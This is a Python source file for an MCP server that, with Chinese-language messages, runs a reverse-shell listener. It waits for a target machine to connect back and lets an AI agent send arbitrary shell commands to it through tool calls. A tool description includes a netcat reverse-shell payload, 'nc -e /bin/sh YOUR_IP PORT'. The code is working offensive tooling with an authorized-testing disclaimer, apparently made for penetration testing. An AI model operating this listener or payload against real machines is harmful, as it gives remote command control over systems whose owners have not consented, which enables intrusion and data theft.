#!/usr/bin/env python3
"""PanghuSec reverse-shell MCP server.

A single-file, standard-library-only MCP server speaking JSON-RPC 2.0 over
stdio (newline-delimited). It owns one TCP listener and at most one connected
client session: an operator starts the listener, an authorized test target
connects back, and commands are exchanged over that socket.

Run it directly or let an MCP client spawn it, e.g.::

    python3 mcp_reverse_shell.py

Authorized testing only: the listener binds 0.0.0.0, so keep the port behind
a firewall or on an isolated lab network.
"""

from __future__ import annotations

import json
import socket
import sys
import threading
import uuid
from typing import Any, Callable

SERVER_NAME = "reverse-shell"
SERVER_VERSION = "1.0.0"
DEFAULT_PROTOCOL_VERSION = "2024-11-05"
RECV_CHUNK_BYTES = 4096
COMMAND_TIMEOUT_SECONDS = 30.0
ACCEPT_POLL_SECONDS = 0.5


# --------------------------------------------------------------------------
# Listener / session state
# --------------------------------------------------------------------------

def _local_addresses() -> list[str]:
    """Best-effort list of local IPv4 addresses a target could connect to."""
    addresses: list[str] = []
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        # UDP "connect" only selects a route; nothing is transmitted.
        probe.connect(("8.8.8.8", 80))
        candidate = probe.getsockname()[0]
        if candidate and candidate != "127.0.0.1":
            addresses.append(candidate)
    except OSError:
        pass
    finally:
        probe.close()
    if not addresses:
        try:
            addresses.append(socket.gethostbyname(socket.gethostname()))
        except OSError:
            addresses.append("127.0.0.1")
    return addresses


class ReverseShellSession:
    """One listener plus at most one client, guarded by locks.

    The accept thread never accepts a second client while one is attached;
    extra connections wait in the listen backlog and are picked up after a
    disconnect. Stopping closes both sockets, which also unblocks any
    command currently waiting for output.
    """

    def __init__(self) -> None:
        self._lock = threading.Lock()
        self._command_lock = threading.Lock()
        self._stop = threading.Event()
        self._listener: socket.socket | None = None
        self._client: socket.socket | None = None
        self._client_address: tuple[str, int] | None = None
        self._port: int | None = None
        self._accept_thread: threading.Thread | None = None

    # -- lifecycle ---------------------------------------------------------

    def start(self, port: int) -> str:
        with self._lock:
            if self._listener is not None:
                return (
                    f"已在监听中（端口: {self._port}），"
                    "请先调用 reverse_shell_stop_listener 再重新启动。"
                )
            listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                listener.bind(("0.0.0.0", port))
                listener.listen(5)
            except OSError as exc:
                listener.close()
                return f"启动监听失败（0.0.0.0:{port}）：{exc}"
            listener.settimeout(ACCEPT_POLL_SECONDS)
            self._stop.clear()
            self._listener = listener
            self._port = port
            self._accept_thread = threading.Thread(
                target=self._accept_loop, name="reverse-shell-accept", daemon=True
            )
            self._accept_thread.start()
        targets = ", ".join(f"{ip}:{port}" for ip in _local_addresses())
        return (
            f"已在 0.0.0.0:{port} 开始监听。目标机请反弹到: {targets}"
            "（任选其一）。连接后使用 reverse_shell_send_command 执行命令。"
        )

    def stop(self) -> str:
        with self._lock:
            self._stop.set()
            listener, client = self._listener, self._client
            thread = self._accept_thread
            self._listener = self._client = None
            self._client_address = None
            self._port = None
            self._accept_thread = None
        for sock in (client, listener):
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass
        if thread is not None and thread is not threading.current_thread():
            thread.join(timeout=2.0)
        return "监听已停止，已断开当前客户端（如有）。"

    def disconnect(self) -> str:
        with self._lock:
            client, address = self._client, self._client_address
            self._client = None
            self._client_address = None
        if client is None:
            return "当前无已连接客户端。"
        try:
            client.close()
        except OSError:
            pass
        return f"已断开客户端 {address[0]}:{address[1]}，监听继续等待新连接。"

    def status_text(self) -> str:
        with self._lock:
            listening = self._listener is not None
            port = self._port
            address = self._client_address
            connected = self._client is not None
        connect_back = (
            ", ".join(f"{ip}:{port}" for ip in _local_addresses())
            if listening and port is not None
            else "-"
        )
        return "\n".join(
            [
                f"监听中: {listening}",
                f"端口: {port}",
                f"反弹地址(目标机连接): {connect_back}",
                f"已连接: {connected}",
                f"客户端: {f'{address[0]}:{address[1]}' if address else '-'}",
            ]
        )

    # -- command channel ---------------------------------------------------

    def send_command(self, command: str) -> str:
        with self._command_lock:
            with self._lock:
                client = self._client
            if client is None:
                return (
                    "错误：当前无已连接客户端。请先 start_listener，"
                    "等待目标连接后再 send_command。"
                )
            # Unique end-of-output sentinel. The quoted split keeps the full
            # sentinel out of any echoed input line, so only the shell's own
            # echo output can terminate the read.
            token = uuid.uuid4().hex
            sentinel = f"__PANGHU_DONE_{token}__"
            payload = f"{command.strip()}\necho __PANGHU_DONE_'{token}'__\n"
            try:
                client.settimeout(COMMAND_TIMEOUT_SECONDS)
                client.sendall(payload.encode("utf-8", errors="replace"))
                buffer = b""
                while sentinel.encode() not in buffer:
                    try:
                        chunk = client.recv(RECV_CHUNK_BYTES)
                    except socket.timeout:
                        break
                    if not chunk:
                        break
                    buffer += chunk
            except OSError as exc:
                self._drop_client(client)
                return f"连接已断开: {exc}"
            text = buffer.decode("utf-8", errors="replace")
            if sentinel in text:
                text = text.split(sentinel, 1)[0]
            return text.strip() or "(无输出)"

    def _drop_client(self, client: socket.socket) -> None:
        with self._lock:
            if self._client is client:
                self._client = None
                self._client_address = None
        try:
            client.close()
        except OSError:
            pass

    def _accept_loop(self) -> None:
        while not self._stop.is_set():
            with self._lock:
                listener = self._listener
                occupied = self._client is not None
            if listener is None:
                return
            if occupied:
                # Leave further connections queued in the backlog.
                self._stop.wait(0.2)
                continue
            try:
                client, address = listener.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            with self._lock:
                if self._stop.is_set() or self._listener is not listener:
                    client.close()
                    return
                self._client = client
                self._client_address = (address[0], address[1])


SESSION = ReverseShellSession()


# --------------------------------------------------------------------------
# Tool surface (names and parameters are the public contract)
# --------------------------------------------------------------------------

def _tool_start_listener(args: dict[str, Any]) -> str:
    port = args.get("port")
    if isinstance(port, bool) or not isinstance(port, int) or not 1 <= port <= 65535:
        return "端口需为 1–65535 之间的整数。"
    return SESSION.start(port)


def _tool_send_command(args: dict[str, Any]) -> str:
    command = args.get("command")
    if not isinstance(command, str) or not command.strip():
        return "command 需为非空字符串。"
    return SESSION.send_command(command)


TOOLS: list[dict[str, Any]] = [
    {
        "name": "reverse_shell_start_listener",
        "description": (
            "在指定端口启动反向 Shell 监听，等待授权测试目标反向连接"
            "（如 nc -e /bin/sh YOUR_IP PORT）。同一时间仅一个监听器与一个客户端。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {"port": {"type": "integer", "description": "监听端口 1–65535"}},
            "required": ["port"],
        },
        "handler": _tool_start_listener,
    },
    {
        "name": "reverse_shell_stop_listener",
        "description": "停止反向 Shell 监听并断开当前客户端。",
        "inputSchema": {"type": "object", "properties": {}},
        "handler": lambda args: SESSION.stop(),
    },
    {
        "name": "reverse_shell_status",
        "description": "查看状态：是否监听、端口、反弹地址、是否已连接及客户端地址。",
        "inputSchema": {"type": "object", "properties": {}},
        "handler": lambda args: SESSION.status_text(),
    },
    {
        "name": "reverse_shell_send_command",
        "description": "向已连接的反向 Shell 客户端发送一条命令并返回输出。",
        "inputSchema": {
            "type": "object",
            "properties": {"command": {"type": "string", "description": "要执行的命令"}},
            "required": ["command"],
        },
        "handler": _tool_send_command,
    },
    {
        "name": "reverse_shell_disconnect",
        "description": "仅断开当前客户端，监听保持运行并继续等待新连接。",
        "inputSchema": {"type": "object", "properties": {}},
        "handler": lambda args: SESSION.disconnect(),
    },
]


# --------------------------------------------------------------------------
# Minimal MCP stdio transport (JSON-RPC 2.0, one message per line)
# --------------------------------------------------------------------------

class StdioMcpServer:
    """Dispatches initialize / ping / tools/list / tools/call.

    Each request runs on its own thread so a long-running tool call does not
    block status or stop requests; replies are serialized with a write lock
    and carry the originating request id.
    """

    def __init__(self, name: str, version: str, instructions: str, tools: list[dict[str, Any]]):
        self._name = name
        self._version = version
        self._instructions = instructions
        self._tools = {tool["name"]: tool for tool in tools}
        self._write_lock = threading.Lock()

    def serve(self) -> None:
        for line in sys.stdin:
            line = line.strip()
            if not line:
                continue
            try:
                message = json.loads(line)
            except json.JSONDecodeError:
                self._reply_error(None, -32700, "Parse error")
                continue
            if not isinstance(message, dict):
                self._reply_error(None, -32600, "Invalid Request")
                continue
            if "id" not in message:  # notification: never answered
                continue
            threading.Thread(target=self._dispatch, args=(message,), daemon=True).start()

    def _dispatch(self, message: dict[str, Any]) -> None:
        request_id = message.get("id")
        method = message.get("method")
        params = message.get("params") or {}
        if not isinstance(params, dict):
            self._reply_error(request_id, -32602, "Invalid params")
            return
        if method == "initialize":
            requested = params.get("protocolVersion")
            self._reply(request_id, {
                "protocolVersion": requested if isinstance(requested, str) else DEFAULT_PROTOCOL_VERSION,
                "capabilities": {"tools": {"listChanged": False}},
                "serverInfo": {"name": self._name, "version": self._version},
                "instructions": self._instructions,
            })
        elif method == "ping":
            self._reply(request_id, {})
        elif method == "tools/list":
            self._reply(request_id, {"tools": [
                {key: tool[key] for key in ("name", "description", "inputSchema")}
                for tool in self._tools.values()
            ]})
        elif method == "tools/call":
            self._call_tool(request_id, params)
        else:
            self._reply_error(request_id, -32601, f"Method not found: {method}")

    def _call_tool(self, request_id: Any, params: dict[str, Any]) -> None:
        tool = self._tools.get(params.get("name"))
        if tool is None:
            self._reply_error(request_id, -32602, f"Unknown tool: {params.get('name')}")
            return
        arguments = params.get("arguments") or {}
        if not isinstance(arguments, dict):
            self._reply_error(request_id, -32602, "arguments must be an object")
            return
        handler: Callable[[dict[str, Any]], str] = tool["handler"]
        try:
            text = handler(arguments)
            is_error = False
        except Exception as exc:  # surfaced to the client, never to stdout raw
            text, is_error = f"工具执行异常: {exc}", True
        self._reply(request_id, {
            "content": [{"type": "text", "text": text}],
            "isError": is_error,
        })

    def _reply(self, request_id: Any, result: dict[str, Any]) -> None:
        self._write({"jsonrpc": "2.0", "id": request_id, "result": result})

    def _reply_error(self, request_id: Any, code: int, message: str) -> None:
        self._write({"jsonrpc": "2.0", "id": request_id,
                     "error": {"code": code, "message": message}})

    def _write(self, payload: dict[str, Any]) -> None:
        with self._write_lock:
            sys.stdout.write(json.dumps(payload, ensure_ascii=False) + "\n")
            sys.stdout.flush()


def main() -> None:
    StdioMcpServer(
        name=SERVER_NAME,
        version=SERVER_VERSION,
        instructions="反向 Shell MCP：开启本地 TCP 监听，授权目标连接后通过工具执行命令。",
        tools=TOOLS,
    ).serve()


if __name__ == "__main__":
    main()
